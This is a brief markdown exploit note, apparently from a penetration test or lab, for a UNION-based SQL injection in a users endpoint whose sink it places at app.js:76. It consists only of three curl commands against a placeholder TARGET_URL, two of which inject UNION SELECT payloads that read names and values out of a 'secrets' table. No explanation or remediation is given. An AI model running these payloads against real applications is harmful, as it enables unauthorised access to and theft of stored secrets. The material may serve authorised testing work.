# UNION-based SQL Injection — sink: app.js:76

## Quick Commands
```bash
curl "http://TARGET_URL/users?id=1"
curl "http://TARGET_URL/users?id=-1%20UNION%20SELECT%201,secret_name,secret_value%20FROM%20secrets--%20-"
curl "http://TARGET_URL/users?id=0%20UNION%20SELECT%20999,secret_name,secret_value%20FROM%20secrets--%20-"
```